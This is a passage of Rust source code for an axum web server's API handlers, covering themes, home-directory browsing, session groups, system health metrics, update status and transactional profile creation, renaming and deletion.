    let resolved = tokio::task::spawn_blocking(move || crate::tui::styles::resolve_theme(&name))
        .await
        .unwrap_or_else(|e| {
            tracing::warn!(error = %e, "theme resolve task panicked, falling back to default");
            crate::tui::styles::resolve_theme("zinc")
        });
    Json(resolved)
}

/// `GET /api/theme/current` returns the resolved theme to paint. Theme is a
/// global preference, not profile-merged, so this reads the global config
/// (see `config::resolve_theme_name`); every surface paints the same theme
/// regardless of the active session profile. Sync work runs in
/// `spawn_blocking`.
pub async fn get_current_theme(
    State(state): State<Arc<AppState>>,
) -> Json<crate::tui::styles::ResolvedTheme> {
    tracing::debug!(target: "http.api.system", profile = %*state.served_profile(), "GET /api/theme/current");
    let resolved = tokio::task::spawn_blocking(move || {
        let name = crate::session::config::resolve_theme_name();
        crate::tui::styles::resolve_theme(&name)
    })
    .await
    .unwrap_or_else(|e| {
        tracing::warn!(error = %e, "current theme resolve task panicked, falling back to default");
        crate::tui::styles::resolve_theme("zinc")
    });
    Json(resolved)
}

// --- Wizard support ---

#[derive(Serialize)]
pub struct ProfileInfo<'a> {
    pub name: &'a str,
    pub is_default: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub description: Option<&'a str>,
}

impl AsRef<str> for ProfileInfo<'_> {
    fn as_ref(&self) -> &str {
        self.name
    }
}

pub async fn list_profiles(State(state): State<Arc<AppState>>) -> impl IntoResponse {
    let snapshot = match state.runtime.snapshot(&state).await {
        Ok(snapshot) => snapshot,
        Err(error) => {
            tracing::debug!(target: "server.runtime", %error, "runtime snapshot failed");
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let mut profiles: Vec<_> = snapshot
        .value
        .contents
        .profiles
        .iter()
        .map(|profile| ProfileInfo {
            name: &profile.name,
            is_default: profile.name == snapshot.value.contents.default_profile,
            description: profile.description.as_deref(),
        })
        .collect();
    crate::session::sort_profiles_for_display(&mut profiles);
    Json(profiles).into_response()
}

#[derive(Deserialize)]
pub struct BrowseQuery {
    pub path: String,
    pub limit: Option<usize>,
    pub filter: Option<String>,
    /// Include dotfile-prefixed directories in the listing. Mirrors the TUI
    /// picker's Ctrl+H toggle (`src/tui/components/dir_picker.rs`). Omitted
    /// means false, so existing callers keep the old behavior.
    #[serde(default)]
    pub show_hidden: bool,
}

#[derive(Serialize)]
pub struct DirEntry {
    pub name: String,
    pub path: String,
    pub is_dir: bool,
    pub is_git_repo: bool,
}

#[derive(Serialize)]
struct BrowseResponse {
    entries: Vec<DirEntry>,
    has_more: bool,
}

pub async fn filesystem_home(State(state): State<Arc<AppState>>) -> impl IntoResponse {
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    match dirs::home_dir() {
        Some(home) => (
            StatusCode::OK,
            Json(serde_json::json!({"path": home.to_string_lossy()})),
        )
            .into_response(),
        None => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(serde_json::json!({"error": "Could not determine home directory"})),
        )
            .into_response(),
    }
}

pub async fn browse_filesystem(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<BrowseQuery>,
) -> impl IntoResponse {
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    let result = tokio::task::spawn_blocking(move || {
        let limit = query.limit.unwrap_or(100);
        let filter = query.filter.map(|f| f.trim().to_lowercase());
        let path = std::path::Path::new(&query.path);
        let canonical = path.canonicalize().map_err(|_| "Path does not exist")?;

        if !canonical.is_dir() {
            return Err("Path is not a directory");
        }

        let home = dirs::home_dir();
        // Security: restrict browsing to the user's home directory
        if let Some(home) = &home {
            if !canonical.starts_with(home) {
                return Err("Path is outside the home directory");
            }
        }

        let mut entries: Vec<DirEntry> = Vec::new();
        let read_dir = std::fs::read_dir(&canonical).map_err(|_| "Cannot read directory")?;

        for entry in read_dir.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            if !query.show_hidden && name.starts_with('.') {
                continue;
            }
            let entry_path = entry.path();
            let is_dir = entry_path.is_dir();
            if !is_dir {
                continue;
            }
            if let Some(filter) = filter.as_deref() {
                if !filter.is_empty() && !name.to_lowercase().contains(filter) {
                    continue;
                }
            }
            // Probing `.git` opens the directory, which prompts under macOS
            // TCC. None of the standard $HOME folders is ever a repo.
            let is_git_repo =
                if crate::process::is_tcc_protected_home_dir(&canonical, &name, home.as_deref()) {
                    false
                } else {
                    entry_path.join(".git").exists()
                };
            entries.push(DirEntry {
                name,
                path: entry_path.to_string_lossy().to_string(),
                is_dir,
                is_git_repo,
            });
        }
        // Cached: `sort_by_cached_key` calls the keyfn O(n) times rather than
        // O(n log n), so the lowercase String is allocated once per entry.
        entries.sort_by_cached_key(|e| e.name.to_lowercase());
        let has_more = entries.len() > limit;
        entries.truncate(limit);
        Ok(BrowseResponse { entries, has_more })
    })
    .await;

    match result {
        Ok(Ok(resp)) => (StatusCode::OK, Json(serde_json::to_value(resp).unwrap())).into_response(),
        Ok(Err(msg)) => api_error(StatusCode::BAD_REQUEST, "browse_failed", msg),
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

#[derive(Debug, PartialEq, Serialize)]
pub struct GroupInfo {
    pub path: String,
    /// Sessions directly in this group, not in its children.
    pub session_count: usize,
    pub archived: bool,
}

#[derive(Deserialize)]
pub struct GroupsQuery {
    profile: Option<String>,
}

/// `GET /api/groups[?profile=]`: the profile's groups for the wizard's Group field.
pub async fn list_groups(
    State(state): State<Arc<AppState>>,
    axum::extract::Query(query): axum::extract::Query<GroupsQuery>,
) -> impl IntoResponse {
    let _namespace = state.profile_namespace.read().await;
    let (profile, stored) = {
        let metadata = state.canonical_metadata.read().await;
        let served = state.served_profile().to_string();
        let name = query.profile.filter(|p| !p.is_empty()).unwrap_or_else(|| {
            if served.is_empty() {
                metadata.default_profile.clone()
            } else {
                served
            }
        });
        let Some(profile) = metadata.profiles.iter().find(|p| p.name == name) else {
            return Json(Vec::<GroupInfo>::new());
        };
        (profile.name.clone(), profile.groups.clone())
    };
    let session_groups: Vec<String> = state
        .instances
        .read()
        .await
        .iter()
        .filter(|inst| {
            inst.source_profile == profile
                && inst.trashed_at.is_none()
                && inst.archived_at.is_none()
        })
        .map(|inst| inst.group_path.clone())
        .collect();
    Json(group_infos(&session_groups, &stored))
}

/// Every group in the profile's tree (stored groups, the groups sessions are in,
/// and each parent of a nested path), with its direct session count, sorted by
/// path. The synthetic Archived, Trash and Scratch sections are left out.
fn group_infos(session_groups: &[String], stored: &[crate::session::Group]) -> Vec<GroupInfo> {
    let tree = crate::session::GroupTree::new_with_group_paths(
        session_groups.iter().map(String::as_str),
        stored,
    );
    let mut counts: HashMap<&str, usize> = HashMap::new();
    for path in session_groups {
        *counts.entry(path.as_str()).or_default() += 1;
    }
    let mut groups: Vec<GroupInfo> = tree
        .get_all_groups()
        .into_iter()
        .filter(|g| !g.path.is_empty() && !crate::session::is_synthetic_project_header(&g.path))
        .map(|g| GroupInfo {
            session_count: counts.get(g.path.as_str()).copied().unwrap_or_default(),
            archived: g.is_archived(),
            path: g.path,
        })
        .collect();
    groups.sort_by(|a, b| a.path.cmp(&b.path));
    groups
}

/// One agent row on the health readout. Every figure is optional for the same
/// reason as on `AgentMetric`: a sandboxed agent's numbers come from the
/// container runtime, which may have no sample to give.
#[derive(Serialize)]
pub struct SystemHealthAgent {
    pub id: String,
    pub title: String,
    pub cpu_fraction: Option<f64>,
    pub memory_bytes: Option<u64>,
    pub procs: Option<usize>,
    pub sandboxed: bool,
}

/// Host headroom plus per-agent usage, as the system-health strip reads it.
/// `status` is the server's own worst-of classification, so both dashboards
/// band a reading identically rather than each re-deriving the thresholds.
#[derive(Serialize)]
pub struct SystemHealth {
    pub status: &'static str,
    pub cpu_fraction: Option<f64>,
    pub memory_used_bytes: u64,
    pub memory_total_bytes: u64,
    pub load_average: Option<[f64; 3]>,
    pub swap_used_bytes: u64,
    pub swap_total_bytes: u64,
    pub agent_count: usize,
    pub proc_count: usize,
    pub agents: Vec<SystemHealthAgent>,
}

pub async fn system_health(State(state): State<Arc<AppState>>) -> axum::response::Response {
    use crate::process::metrics::pressure_band;

    // The per-agent rows are the population CityHall hides: the sampler's
    // `eligible_instance` selects the non-structured sessions that
    // `list_sessions` filters out and `sessions/search` refuses, so serving
    // this would hand a locked-down client their ids and titles. See #7.
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }

    let instances = state.instances.read().await.clone();
    // Sampling walks the host process table, shells out to tmux, and may read
    // container stats, so it runs off the async workers: a tmux stall would
    // otherwise hold one for as long as its timeout. The sampler's lock is
    // taken inside that work, not around it, so two concurrent polls still
    // cannot interleave their CPU deltas and report nonsense to both.
    let sampler_state = Arc::clone(&state);
    let snapshot = tokio::task::spawn_blocking(move || {
        let mut sampler = sampler_state.metrics_sampler.blocking_lock();
        sampler.sample(&instances)
    })
    .await
    .unwrap_or_default();

    Json(SystemHealth {
        status: pressure_band(&snapshot.memory).as_str(),
        cpu_fraction: snapshot.system.cpu_fraction,
        memory_used_bytes: snapshot.memory.used_bytes(),
        memory_total_bytes: snapshot.memory.total_bytes,
        load_average: snapshot.system.load_average,
        swap_used_bytes: snapshot.system.swap_used_bytes,
        swap_total_bytes: snapshot.system.swap_total_bytes,
        agent_count: snapshot.counts.agents,
        proc_count: snapshot.counts.procs,
        agents: snapshot
            .agents
            .into_iter()
            .map(|a| SystemHealthAgent {
                id: a.id,
                title: a.title,
                cpu_fraction: a.cpu_fraction,
                memory_bytes: a.rss_bytes,
                procs: a.procs,
                sandboxed: a.sandboxed,
            })
            .collect(),
    })
    .into_response()
}

#[derive(Serialize)]
pub struct DockerStatus {
    pub available: bool,
    /// The configured runtime's config value (`docker`, `podman`,
    /// `apple_container`), also when it is down.
    pub runtime: Option<String>,
    /// Its display name ("Apple Container"), for messages that name it.
    pub runtime_name: Option<&'static str>,
}

pub async fn docker_status() -> Json<DockerStatus> {
    let result = tokio::task::spawn_blocking(|| {
        let runtime = crate::containers::get_container_runtime();
        let available = runtime.is_available() && runtime.is_daemon_running();
        let config = crate::session::Config::load_or_warn();
        DockerStatus {
            available,
            runtime_name: Some(runtime.display_name()),
            runtime: Some(
                serde_json::to_value(config.sandbox.container_runtime)
                    .ok()
                    .and_then(|v| v.as_str().map(String::from))
                    .unwrap_or_else(|| "docker".to_string()),
            ),
        }
    })
    .await
    .unwrap_or(DockerStatus {
        available: false,
        runtime: None,
        runtime_name: None,
    });
    Json(result)
}

/// Read-only runtime view of the `aoe serve` daemon's sleep-inhibit reconciler.
/// Derived from a snapshot the poll loop publishes plus the live backend latch;
/// never a control surface.
#[derive(Serialize)]
pub struct SleepInhibitStatus {
    /// The `session.prevent_sleep_when_active` toggle as the reconciler last
    /// read it: the raw config toggle only, not the reconciler's `desired`
    /// (which also folds in recent activity), nor whether an assertion is held.
    pub prevent_sleep_enabled: bool,
    /// Whether the daemon is holding an OS sleep assertion, as of the last
    /// reconcile. Refreshed on the poll loop's interval, so it can trail the
    /// death of the backing child (an external kill, or a backend that spawns
    /// then fails, as on WSL2 with no logind) by up to that interval. Requires
    /// both a retained inhibitor slot and an available backend, so a slot
    /// lingering under the unavailable latch does not report held.
    pub currently_held: bool,
    /// Whether a real OS backend is still believed able to hold the assertion
    /// on this host. Optimistic: `true` means no failure has latched yet, not
    /// that the backend was verified working. It is never actively probed, so
    /// while the toggle is off the backend is never exercised and this stays
    /// `true` even on a host where it would fail. `false` once a failure
    /// latches, and false on unsupported platforms.
    pub backend_available: bool,
}

/// Fold the reconciler snapshot bits and the live backend-availability read into
/// the reported status. `currently_held` gates the retained slot on the backend
/// being available, so the unavailable latch (which keeps a doomed slot around
/// to suppress respawns) and the no-op platform backend never report held.
fn derive_sleep_inhibit_status(
    prevent_sleep_enabled: bool,
    slot_present: bool,
    backend_available: bool,
) -> SleepInhibitStatus {
    SleepInhibitStatus {
        prevent_sleep_enabled,
        currently_held: slot_present && backend_available,
        backend_available,
    }
}

#[derive(Serialize)]
pub struct ServerAbout {
    pub version: String,
    pub auth_required: bool,
    pub passphrase_enabled: bool,
    /// Resolved value of `--auth`: `"token"`, `"passphrase"`, or
    /// `"none"`. The frontend Security panel renders the explicit mode
    /// label off this so `--auth=passphrase` is not mislabeled as
    /// `--no-auth`. Derived from `token_manager.is_no_auth()` plus
    /// `login_manager.is_enabled()` because the CLI mode is not
    /// retained in `AppState` (only its effects are).
    pub auth_mode: &'static str,
    pub read_only: bool,
    pub behind_tunnel: bool,
    /// CityHall client mode (`AOE_CITYHALL_MODE`). Drives the web
    /// dashboard's locked-down end-user client: composer + structured
    /// view only, name-only session creation, theme-only settings, and
    /// no terminal / diff / project-management surfaces. See #7.
    pub cityhall_mode: bool,
    pub profile: String,
    /// Resolved value of `acp.show_tool_durations` from the active
    /// profile's config. Drives the per-tool elapsed-time label in the
    /// web UI; cross-device since it lives in config.toml.
    pub acp_show_tool_durations: bool,
    /// Resolved `acp.wrap_tool_output`: the initial line-wrap state of tool
    /// output blocks in the web UI.
    pub acp_wrap_tool_output: bool,
    /// Resolved value of `acp.replay_events` from the active
    /// profile's config. Per-session retention cap on the acp
    /// event log; 0 means unlimited. The web client mirrors this on
    /// its in-memory activity buffer so the rendered transcript
    /// honours the user's chosen ceiling instead of clipping at a
    /// hard-coded constant. See #1111.
    pub acp_replay_events: u32,
    /// Resolved value of `acp.compaction_reminder` from the active
    /// profile. Gates the structured view's compaction reminder; off by
    /// default. See #3253.
    pub acp_compaction_reminder: bool,
    /// Resolved value of `acp.compaction_reminder_percent` from the
    /// active profile. Context-window percentage at which the reminder
    /// appears.
    pub acp_compaction_reminder_percent: u8,
    /// Resolved `acp.notice_display`: how the structured view shows agent notices.
    pub acp_notice_display: crate::session::config::NoticeDisplay,
    /// Resolved `acp.notice_timeout_secs`, used when `acp_notice_display` is `timeout`.
    pub acp_notice_timeout_secs: u32,
    /// `"debug"` when built with `debug_assertions`, else `"release"`. The web
    /// UI renders a DEV badge from it so concurrent debug (8081) and release
    /// (8080) instances are distinguishable, PWA installs included.
    pub build_flavor: &'static str,
    /// Content-hashed entry bundle name (`index-<hash>.js`) of the
    /// embedded dashboard build. The client compares this against its
    /// own entry script tag and offers a reload when they differ, so
    /// installed PWAs (which have no refresh affordance) pick up new
    /// dashboard code after the binary updates.
    pub web_build_id: Option<&'static str>,
    /// Read-only runtime state of the daemon's sleep-inhibit reconciler.
    pub sleep_inhibit: SleepInhibitStatus,
    /// This daemon run's id, which the web client sends back as a create's
    /// `retry_origin` so a restarted daemon never re-runs an attempt it cannot see.
    pub create_boot_id: String,
    /// The Daemon's OS from its build target, as `std::env::consts::OS` names it
    /// (`"linux"`, `"macos"`), so a Client can offer settings that apply on one OS only.
    pub platform: &'static str,
}

pub async fn get_about(State(state): State<Arc<AppState>>) -> Json<ServerAbout> {
    let auth_required = !state.token_manager.is_no_auth().await;
    let passphrase_enabled = state.login_manager.is_enabled();
    let auth_mode =
        crate::server::resolve_auth_mode(&state.token_manager, &state.login_manager).await;
    let _namespace = state.profile_namespace.read().await;
    let profile = state.served_profile().to_string();
    let acp_cfg = crate::session::config::profile_config::resolve_config_or_warn(&profile).acp;
    let acp_show_tool_durations = acp_cfg.show_tool_durations;
    let acp_wrap_tool_output = acp_cfg.wrap_tool_output;
    let acp_replay_events = acp_cfg.replay_events;
    let acp_compaction_reminder = acp_cfg.compaction_reminder;
    let acp_compaction_reminder_percent = acp_cfg.compaction_reminder_percent;
    let acp_notice_display = acp_cfg.notice_display;
    let acp_notice_timeout_secs = acp_cfg.notice_timeout_secs;
    let snapshot = state
        .sleep_inhibit_snapshot
        .load(std::sync::atomic::Ordering::Relaxed);
    let sleep_inhibit = derive_sleep_inhibit_status(
        snapshot & crate::server::SLEEP_INHIBIT_SNAPSHOT_ENABLED != 0,
        snapshot & crate::server::SLEEP_INHIBIT_SNAPSHOT_SLOT_PRESENT != 0,
        crate::process::sleep_inhibit_backend_available(),
    );
    Json(ServerAbout {
        version: env!("CARGO_PKG_VERSION").to_string(),
        auth_required,
        passphrase_enabled,
        auth_mode,
        read_only: state.read_only,
        behind_tunnel: state.behind_tunnel,
        cityhall_mode: state.cityhall_mode,
        profile,
        acp_show_tool_durations,
        acp_wrap_tool_output,
        acp_replay_events,
        acp_compaction_reminder,
        acp_compaction_reminder_percent,
        acp_notice_display,
        acp_notice_timeout_secs,
        build_flavor: if cfg!(debug_assertions) {
            "debug"
        } else {
            "release"
        },
        web_build_id: crate::server::web_build_id(),
        sleep_inhibit,
        create_boot_id: state.create_progress.boot_id().to_string(),
        platform: std::env::consts::OS,
    })
}

// --- Update status ---

/// Web-facing snapshot of `update::check_for_update`. `update_check_mode`
/// mirrors `updates.update_check_mode` so the frontend can hide its banner
/// (mode = `off`) or skip nagging while a background install runs
/// (mode = `auto`) without separately fetching settings. See #984 and #1140.
#[derive(Serialize)]
pub struct UpdateStatusResponse {
    pub update_check_mode: crate::session::config::UpdateCheckMode,
    pub current_version: String,
    pub latest_version: Option<String>,
    pub update_available: bool,
    pub release_url: Option<String>,
    /// Set when the GitHub check failed (e.g. rate-limited, offline).
    /// Frontend keeps polling on its normal cadence; the banner stays
    /// hidden until a successful poll. The error is exposed so the
    /// settings UI can surface a one-liner if useful later.
    pub error: Option<String>,
    /// The version the user has already dismissed the update banner for,
    /// from the shared `app_state.dismissed_update_version`. Server-side so a
    /// dismissal sticks across devices and matches the TUI (#release-notes
    /// should only be acknowledged once, not per browser).
    pub dismissed_version: Option<String>,
    /// How the Daemon's own binary was installed, so the banner can say how to update it.
    pub install_method: crate::update::install::InstallKind,
    /// What to run on the Daemon's machine to update; with checks off, a command that does not
    /// rely on them.
    pub update_command: String,
}

pub async fn get_update_status(State(state): State<Arc<AppState>>) -> Json<UpdateStatusResponse> {
    let namespace = state.profile_namespace.read().await;
    let profile = state.served_profile().to_string();
    let cfg = crate::session::config::profile_config::resolve_config_or_warn(&profile);
    drop(namespace);
    let current = env!("CARGO_PKG_VERSION").to_string();
    let mode = cfg.updates.update_check_mode;

    if !mode.is_enabled() {
        let install = crate::update::install::detected_install().await;
        let update_command = install.update_command_without_checks(&current);
        let install_method = install.kind;
        return Json(UpdateStatusResponse {
            update_check_mode: mode,
            current_version: current,
            latest_version: None,
            update_available: false,
            release_url: None,
            error: None,
            dismissed_version: cfg.app_state.dismissed_update_version.clone(),
            install_method,
            update_command,
        });
    }

    let install_method = crate::update::install::install_kind().await;
    let update_command = install_method.update_command().to_string();

    match crate::update::check_for_update(&current, false).await {
        Ok(info) => {
            // Same rule as the TUI: hide an update `aoe update` can't install yet.
            let update_available = info.available
                && crate::update::install::update_actionable(&info.latest_version).await;
            let release_url = if info.latest_version.is_empty() {
                None
            } else {
                Some(crate::update::release_page_url(&info.latest_version))
            };
            Json(UpdateStatusResponse {
                update_check_mode: mode,
                current_version: info.current_version,
                latest_version: if info.latest_version.is_empty() {
                    None
                } else {
                    Some(info.latest_version)
                },
                update_available,
                release_url,
                error: None,
                dismissed_version: cfg.app_state.dismissed_update_version.clone(),
                install_method,
                update_command,
            })
        }
        Err(e) => Json(UpdateStatusResponse {
            update_check_mode: mode,
            current_version: current,
            latest_version: None,
            update_available: false,
            release_url: None,
            error: Some(e.to_string()),
            dismissed_version: cfg.app_state.dismissed_update_version.clone(),
            install_method,
            update_command,
        }),
    }
}

// --- Profile management ---

#[cfg(test)]
struct ProfileCommitPause {
    profile: String,
    entered: tokio::sync::oneshot::Sender<()>,
    resume: std::sync::mpsc::Receiver<()>,
}

#[cfg(test)]
static PROFILE_COMMIT_PAUSE: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses an Agent default model PUT for `profile` after its profile check, before its write.
#[cfg(test)]
static AGENT_DEFAULT_MODEL_CHECKED: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses an Agent default model PUT for `profile` after it reads the machine config.
#[cfg(test)]
static AGENT_DEFAULT_MODEL_READ: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses a settings save of `profile` after its profile check, before its write.
#[cfg(test)]
static PROFILE_PATCH_CHECKED: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses a settings save of `profile` before it reads back the layer it answers with.
#[cfg(test)]
static SETTINGS_READ_BACK: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

/// Pauses a machine-wide settings save stamped from tab `profile` once its write has landed.
#[cfg(test)]
static MACHINE_SETTINGS_WRITTEN: std::sync::Mutex<Option<ProfileCommitPause>> =
    std::sync::Mutex::new(None);

#[cfg(test)]
fn settings_write_pause(slot: &std::sync::Mutex<Option<ProfileCommitPause>>, profile: &str) {
    let pause = slot
        .lock()
        .unwrap()
        .take_if(|pause| pause.profile == profile);
    if let Some(pause) = pause {
        let _ = pause.entered.send(());
        pause
            .resume
            .recv_timeout(std::time::Duration::from_secs(10))
            .unwrap();
    }
}

async fn commit_profile(
    state: Arc<AppState>,
    mutation: crate::daemon::ProfileMutation,
) -> axum::response::Response {
    use crate::daemon::ProfileMutation;

    let names = match &mutation {
        ProfileMutation::Create(body) => [Some(body.name.as_str()), None],
        ProfileMutation::Rename { name, body } => {
            [Some(name.as_str()), Some(body.new_name.as_str())]
        }
        ProfileMutation::Delete { name, query } => {
            [Some(name.as_str()), query.replacement_default.as_deref()]
        }
        ProfileMutation::SetDefault(body) => [Some(body.name.as_str()), None],
    };
    for name in names.into_iter().flatten() {
        if let Err(error) = validate_profile_name(name) {
            return api_error(StatusCode::BAD_REQUEST, "validation_failed", error);
        }
    }
    match state
        .runtime
        .work
        .run(
            "profile.catalogue",
            commit_profile_owned(state.clone(), mutation),
        )
        .await
    {
        Ok(response) => response,
        Err(crate::server::runtime::RuntimeWorkError::ShuttingDown) => {
            StatusCode::SERVICE_UNAVAILABLE.into_response()
        }
        Err(crate::server::runtime::RuntimeWorkError::Interrupted) => {
            StatusCode::INTERNAL_SERVER_ERROR.into_response()
        }
    }
}

async fn commit_profile_owned(
    state: Arc<AppState>,
    mutation: crate::daemon::ProfileMutation,
) -> axum::response::Response {
    use crate::daemon::{ProfileMutation, ReloadFailureCode, RuntimeHealth};
    use crate::server::reload::{load_configuration_profiles, merge_loaded_rows};

    let transaction = tokio::select! {
        _ = state.shutdown.cancelled() => return StatusCode::SERVICE_UNAVAILABLE.into_response(),
        transaction = crate::daemon::lifecycle::Transaction::acquire() => match transaction {
            Ok(transaction) => transaction,
            Err(error) => {
                tracing::warn!(target: "http.api.system", %error, "profile catalogue ownership unavailable");
                return (StatusCode::CONFLICT, crate::daemon::ApiErrorCode::LifecycleLocked.header(),
                    Json(serde_json::json!({"error": "lifecycle_busy", "message": "Daemon lifecycle is busy"}))).into_response();
            }
        },
    };
    let namespace = tokio::select! {
        _ = state.shutdown.cancelled() => return StatusCode::SERVICE_UNAVAILABLE.into_response(),
        namespace = state.profile_namespace.write() => namespace,
    };
    if matches!(&mutation, ProfileMutation::Delete { name, .. } if name == &*state.served_profile())
    {
        return api_error(
            StatusCode::CONFLICT,
            "served_profile",
            "The profile served by this daemon cannot be deleted",
        );
    }
    let creation_active = match &mutation {
        ProfileMutation::Rename { name, .. } | ProfileMutation::Delete { name, .. } => {
            state.session_service.has_profile_creation(name)
        }
        _ => false,
    };
    if creation_active {
        return (
            StatusCode::CONFLICT,
            crate::daemon::ApiErrorCode::LifecycleLocked.header(),
            Json(serde_json::json!({"error": "lifecycle_busy", "message": "Profile has an active creation"})),
        ).into_response();
    }
    let file_watch = state.file_watch.clone();
    let service = state.session_service.clone();
    let runtime = tokio::runtime::Handle::current();
    let prepared = tokio::task::spawn_blocking(move || {
        let identity = crate::session::acquire_session_identity_lock()?;
        let reload = runtime.block_on(service.disk_reload_guard());
        let catalogue = crate::session::ProfileCatalogueTransaction::with_locked_identity(
            transaction,
            identity,
        )?;
        let loaded = load_configuration_profiles(&file_watch).map(|loaded| loaded.native_health());
        Ok::<_, anyhow::Error>((catalogue, loaded, reload))
    })
    .await
    .map_err(anyhow::Error::from)
    .and_then(|result| result);
    let (catalogue, preflight, reload) = match prepared {
        Ok(prepared) => prepared,
        Err(error) => {
            tracing::warn!(target: "http.api.system", %error, "profile catalogue preparation failed");
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let preflight_health = match preflight {
        Ok(health) => health,
        Err(error) => {
            state.mark_reload_failure(error.health).await;
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let publication = state.publication.write().await;
    if *state.canonical_health.read().await != RuntimeHealth::Healthy
        && preflight_health == RuntimeHealth::Healthy
    {
        return StatusCode::SERVICE_UNAVAILABLE.into_response();
    }
    let file_watch = state.file_watch.clone();
    let committed = tokio::task::spawn_blocking(move || {
        let mut directory_moved = false;
        let result = match &mutation {
            ProfileMutation::Create(body) => catalogue.create(&body.name),
            ProfileMutation::Rename { name, body } => {
                let outcome = catalogue.rename(name, &body.new_name);
                directory_moved = outcome.directory_moved;
                outcome.result
            }
            ProfileMutation::Delete { name, query } => catalogue
                .delete(name, query.replacement_default.as_deref())
                .map(|_| ()),
            ProfileMutation::SetDefault(body) => catalogue.set_default(&body.name),
        };
        let loaded = load_configuration_profiles(&file_watch);
        #[cfg(test)]
        {
            let pause = {
                let mut slot = PROFILE_COMMIT_PAUSE.lock().unwrap();
                if slot.as_ref().is_some_and(|pause| matches!(&mutation,
                    ProfileMutation::Rename { name, .. } | ProfileMutation::Delete { name, .. } if name == &pause.profile)) {
                    slot.take()
                } else { None }
            };
            if let Some(pause) = pause {
                let _ = pause.entered.send(());
                pause.resume.recv_timeout(std::time::Duration::from_secs(10)).unwrap();
            }
        }
        (catalogue, mutation, directory_moved, result, loaded, reload)
    })
    .await;
    let (catalogue, mutation, directory_moved, result, loaded, reload) = match committed {
        Ok(committed) => committed,
        Err(error) => {
            tracing::warn!(target: "http.api.system", %error, "profile catalogue commit task failed");
            *state.canonical_health.write().await = RuntimeHealth::Degraded {
                code: ReloadFailureCode::Metadata,
                profiles: Vec::new(),
            };
            state.runtime.request_publish();
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    if directory_moved {
        if let ProfileMutation::Rename { name, body } = &mutation {
            state.rename_served_profile(name, &body.new_name);
            crate::server::rename_profile_disk_watch(&state, name, &body.new_name).await;
        }
    }
    let loaded = match loaded {
        Ok(loaded) => loaded,
        Err(error) => {
            *state.canonical_health.write().await = error.health;
            state.runtime.request_publish();
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    let health = loaded.native_health();
    let suppressed =
        crate::session::recovery::snapshot_recently_restarted(&state.recently_restarted);
    merge_loaded_rows(
        &mut *state.instances.write().await,
        loaded.instances,
        crate::server::state::StatusSource::DiskOnly,
        &suppressed,
    );
    *state.canonical_metadata.write().await = loaded.metadata;
    state
        .runtime_read_cache
        .write()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .inventory = loaded.inventory;
    *state.canonical_health.write().await = health;
    state
        .mutation_epoch
        .fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    state.runtime.request_publish();
    drop(publication);
    drop(reload);

    if result.is_ok() {
        match &mutation {
            ProfileMutation::Create(body) => {
                crate::server::add_profile_disk_watch(&state, &body.name).await
            }
            ProfileMutation::Rename { .. } => {}
            ProfileMutation::Delete { name, .. } => {
                crate::server::remove_profile_disk_watch(&state, name).await
            }
            ProfileMutation::SetDefault(_) => {}
        }
    }
    drop(namespace);
    drop(catalogue);
    let snapshot = match state.runtime.publish(&state).await {
        Ok(snapshot) => snapshot,
        Err(error) => {
            tracing::debug!(target: "server.runtime", %error, "runtime publish failed");
            return StatusCode::SERVICE_UNAVAILABLE.into_response();
        }
    };
    if let Err(error) = result {
        if error.is::<crate::session::purge_owners::ProfileHasPendingPurges>() {
            return (
                StatusCode::CONFLICT,
                crate::daemon::ApiErrorCode::LifecycleLocked.header(),
                Json(serde_json::json!({"error": "pending_purge", "message": error.to_string()})),
            )
                .into_response();
        }
        let code = match &mutation {
            ProfileMutation::Create(_) => "create_failed",
            ProfileMutation::Rename { .. } => "rename_failed",
            ProfileMutation::Delete { .. } => "delete_failed",
            ProfileMutation::SetDefault(_) => "update_failed",
        };
        tracing::warn!(target: "http.api.system", op = code, %error, "profile mutation failed");
        return api_error(StatusCode::BAD_REQUEST, code, error.to_string());
    }
    match &mutation {
        ProfileMutation::Create(body) => {
            tracing::info!(target: "http.api.system", name = %body.name, "profile created")
        }
        ProfileMutation::Rename { name, body } => {
            tracing::info!(target: "http.api.system", %name, new_name = %body.new_name, "profile renamed")
        }
        ProfileMutation::Delete { name, query } => {
            tracing::info!(target: "http.api.system", %name, replacement_default = ?query.replacement_default, "profile deleted")
        }
        ProfileMutation::SetDefault(body) => {
            tracing::info!(target: "http.api.system", name = %body.name, "default profile set")
        }
    }
    let status = if matches!(mutation, ProfileMutation::Create(_)) {
        StatusCode::CREATED
    } else {
        StatusCode::OK
    };
    crate::server::runtime::mutation_response(
        &snapshot.value.cursor,
        (status, Json(serde_json::json!({"ok": true}))),
    )
}

pub async fn create_profile(
    State(state): State<Arc<AppState>>,
    body: Result<Json<crate::daemon::CreateProfileBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(error) => return error.into_response(),
    };
    commit_profile(state, crate::daemon::ProfileMutation::Create(body)).await
}

pub async fn delete_profile(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(name): axum::extract::Path<String>,
    query: Result<
        axum::extract::Query<crate::daemon::DeleteProfileQuery>,
